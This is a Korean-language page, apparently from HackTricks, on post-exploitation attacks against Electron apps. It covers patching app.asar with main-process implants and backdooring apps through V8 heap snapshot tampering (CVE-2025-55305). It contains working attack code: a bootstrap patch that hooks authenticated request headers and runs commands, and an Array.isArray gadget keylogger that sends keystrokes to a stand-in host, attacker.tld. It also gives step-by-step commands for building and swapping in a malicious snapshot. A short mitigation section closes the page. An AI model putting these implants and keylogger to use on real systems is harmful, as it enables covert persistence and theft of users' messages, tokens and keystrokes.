# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Electron 로컬 코드 삽입 및 스냅샷 변조

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron 로컬 코드 삽입

로컬에 설치된 Electron 애플리케이션을 수정하거나 계측할 수 있다면, 임의의 JavaScript를 실행하도록 만들 수 있습니다. 다음을 참조하세요.


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

로컬 Node 인스펙터 또는 Chromium DevTools 디버깅 인터페이스에 대해서는 [Node 인스펙터/CEF 디버그 악용](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md)을 참조하세요.

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>침해 후: ASAR/메인 프로세스 임플란트

Electron 앱 리소스 디렉터리에 대한 **쓰기 권한**을 얻었다면, 매우 실용적인 침해 후 공격 수단은 **`app.asar` 패치** (또는 앱이 불러오는 JS 진입점 패치) 후 사용자가 앱을 다시 실행할 때까지 기다리는 것입니다. 렌더러에만 영향을 주는 XSS와 달리, **메인 프로세스**에서 로드된 코드는 앱의 **Node.js 런타임**에서 실행되므로, 대개 **파일 시스템**에 접근하고 명령을 실행하며 Electron API를 후킹할 수 있고, 인증된 애플리케이션 상태도 확인할 수 있습니다.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

일반적인 작업 흐름:

1. `app.asar`를 추출하고 `package.json`(`main`) 또는 기존 시작 로직에서 실제 부트스트랩 파일을 찾습니다.
2. **메인 프로세스**에 작은 로더(또는 프리로드/메인 프로세스 후크)를 추가한 다음 아카이브를 다시 패키징합니다.
3. 애플리케이션이 다시 시작될 때까지 기다린 후, 사용자가 데스크톱 앱의 잠금을 해제하거나 인증을 마치면 임플란트를 사용해 런타임 데이터를 수집합니다.

최소 부트스트랩 패치 예시:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

실질적인 영향:

- **신뢰된 클라이언트 데이터 탈취**: 데스크톱 앱이 사용자를 위해 데이터를 복호화하거나 로드하면, 임플란트는 런타임에서 해당 데이터를 읽을 수 있습니다. 따라서 **E2EE 메시징 클라이언트** (Signal/Slack/Mattermost)와 **볼트/비밀 정보 관리자**는 엔드포인트 계층에서도 여전히 매력적인 표적입니다.
- **세션/토큰 악용**: Electron 임플란트는 실행 중인 클라이언트에 노출된 앱 쿠키, 베어러 토큰, 요청 헤더, 워크스페이스 파일 또는 저장소 인증 정보를 탈취할 수 있습니다(예: 인증된 VS Code 확장 프로그램 또는 Git 통합 기능).
- **피해자 컨텍스트로 피벗**: 패치된 앱은 피해자의 IP, TLS 핑거프린트, 애플리케이션 세션을 재사용해 피해자 워크스테이션을 통해 요청을 프록시할 수 있으므로, 원시 토큰만 유출하는 데 그치지 않습니다.

> [!NOTE]
> 대상에서 **ASAR 무결성** / **OnlyLoadAppFromAsar** 또는 강화된 Electron **퓨즈**를 활성화한 경우, 다른 로컬 코드 로딩 수단(예: 퓨즈 악용 또는 스냅샷 변조)이 필요할 수 있습니다. 로컬 임플란트 옵션과 퓨즈 세부 정보는 macOS 전용 삽입 페이지를 참조하세요.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>V8 힙 스냅샷 변조를 통한 로컬 백도어 삽입(Electron/Chromium) – CVE-2025-55305

Electron 및 Chromium 기반 앱은 시작 시 미리 빌드된 V8 힙 스냅샷(`v8_context_snapshot.bin`, 선택적으로 `browser_v8_context_snapshot.bin`)을 역직렬화해 각 V8 아이솔레이트(메인, 프리로드, 렌더러)를 초기화합니다. 과거에는 Electron의 무결성 퓨즈가 이러한 스냅샷을 실행 가능한 콘텐츠로 취급하지 않았기 때문에, 퓨즈 기반 무결성 적용과 OS 코드 서명 검사를 모두 우회했습니다. 그 결과, 사용자가 쓸 수 있는 설치 경로에서 스냅샷을 교체하면 서명된 바이너리나 ASAR를 수정하지 않고도 앱 내부에서 은밀하고 지속적인 코드 실행이 가능했습니다.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>핵심 사항

- 무결성 공백: `EnableEmbeddedAsarIntegrityValidation` 및 `OnlyLoadAppFromAsar`는 ASAR 내부의 앱 JavaScript를 검증하지만, V8 힙 스냅샷은 검사하지 않았습니다(CVE-2025-55305). Chromium도 마찬가지로 스냅샷의 무결성을 검사하지 않습니다.<sup>[[3]](#references)[[4]](#references)</sup>
- 공격 전제 조건: 앱 설치 디렉터리에 로컬 파일을 쓸 수 있어야 합니다. Electron 앱이나 Chromium 브라우저가 사용자가 쓸 수 있는 경로에 설치된 시스템에서는 흔히 해당합니다(예: Windows의 %AppData%\Local; macOS의 /Applications는 일부 제한 사항이 있음).
- 영향: 자주 사용되는 내장 기능(‘가젯’)을 변조해 모든 아이솔레이트에서 공격자가 제어하는 JavaScript를 안정적으로 실행할 수 있으며, 이를 통해 지속성과 코드 서명 검증 우회를 가능하게 합니다.
- 영향을 받는 대상: 사용자 쓰기 가능 위치에서 스냅샷을 불러오는 Electron 앱(퓨즈가 활성화된 경우에도 해당)과 Chromium 기반 브라우저.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Chromium을 빌드하지 않고 악성 스냅샷 생성하기

- 미리 빌드된 `electron-mksnapshot` 패키지를 사용해 페이로드 JS를 스냅샷으로 컴파일한 다음, 애플리케이션의 `v8_context_snapshot.bin`을 덮어씁니다.<sup>[[5]](#references)[[6]](#references)</sup>

`Array.isArray`가 호출될 때 예외를 발생시키는 최소 페이로드:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>아이솔레이트에 따라 페이로드 라우팅(메인과 렌더러에서 서로 다른 코드 실행)

- 메인 프로세스 감지: `process.pid`, `process.binding()`, `process.dlopen`과 같은 Node 전용 전역은 메인 프로세스 아이솔레이트에 존재합니다.
- 브라우저/렌더러 감지: `alert`과 같은 브라우저 전용 전역은 문서 컨텍스트에서 실행할 때 사용할 수 있습니다.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>메인 프로세스의 Node 기능을 한 번 검사하는 가젯 예제

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>렌더러/브라우저 컨텍스트 데이터 탈취 PoC(예: Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>공격자 작업 흐름

1) 공통 내장 기능(예: `Array.isArray`)을 변조하고 필요에 따라 아이솔레이트별 분기 처리를 하는 `payload.js`를 작성합니다.
2) 대상 Electron 메이저 버전과 일치하는 메이저 버전의 `electron-mksnapshot`을 사용해 Chromium 소스 없이 스냅샷을 빌드합니다:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) 퓨즈 설정에 따라 대상 애플리케이션의 스냅샷 파일을 덮어씁니다:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin`(메인 프로세스가 아닌 프로세스에서 사용되며, 별도 브라우저 스냅샷 퓨즈가 활성화되지 않은 경우 메인 프로세스에서도 사용됨)
   - `browser_v8_context_snapshot.bin`(`LoadBrowserProcessSpecificV8Snapshot`이 활성화된 경우 메인 프로세스에서 사용됨)
4) 애플리케이션을 실행합니다. 선택한 내장 기능이 사용될 때마다 가젯이 실행됩니다.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>참고 및 고려 사항

- 무결성/서명 우회: 코드 서명 검사에서는 스냅샷 파일을 네이티브 실행 파일로 취급하지 않으며, (과거에는) Electron 퓨즈나 Chromium 무결성 제어의 적용 대상도 아니었습니다.
- 지속성: 사용자가 쓸 수 있는 설치 경로의 스냅샷을 교체하면 일반적으로 앱을 재시작한 후에도 변경 사항이 유지되며, 서명된 정상 앱처럼 보입니다.
- Chromium 브라우저: 사용자 쓰기 가능 위치에 설치된 Chrome 및 파생 브라우저에도 같은 변조 방식이 적용됩니다. Chrome에는 다른 무결성 완화책이 있지만, 물리적으로 로컬에서 수행하는 공격은 위협 모델에서 명시적으로 제외합니다.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>탐지 및 완화

- 스냅샷을 실행 가능한 콘텐츠로 취급하고 무결성 적용 대상에 포함합니다(CVE-2025-55305 수정 사항).
- 관리자만 쓰기 가능한 설치 위치를 우선 사용하고, `v8_context_snapshot.bin` 및 `browser_v8_context_snapshot.bin`의 해시를 기준값으로 설정해 모니터링합니다.
- 초기 런타임의 내장 기능 변조와 예상치 못한 스냅샷 변경을 탐지하고, 역직렬화된 스냅샷이 예상 값과 일치하지 않으면 경고합니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [JS-Tap v3: JavaScript 임플란트를 이용한 엔드포인트 사후 침투](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [코드 무결성 검사를 우회해 Signal, 1Password, Slack 등을 로컬에서 백도어로 감염시키기](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Electron 퓨즈](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Electron ASAR 무결성](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [V8 사용자 지정 시작 스냅샷](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: 서명되지 않은 코드 로드 비활성화(CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Chrome 보안 FAQ: 물리적으로 로컬에서 이루어지는 공격은 범위에서 제외](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
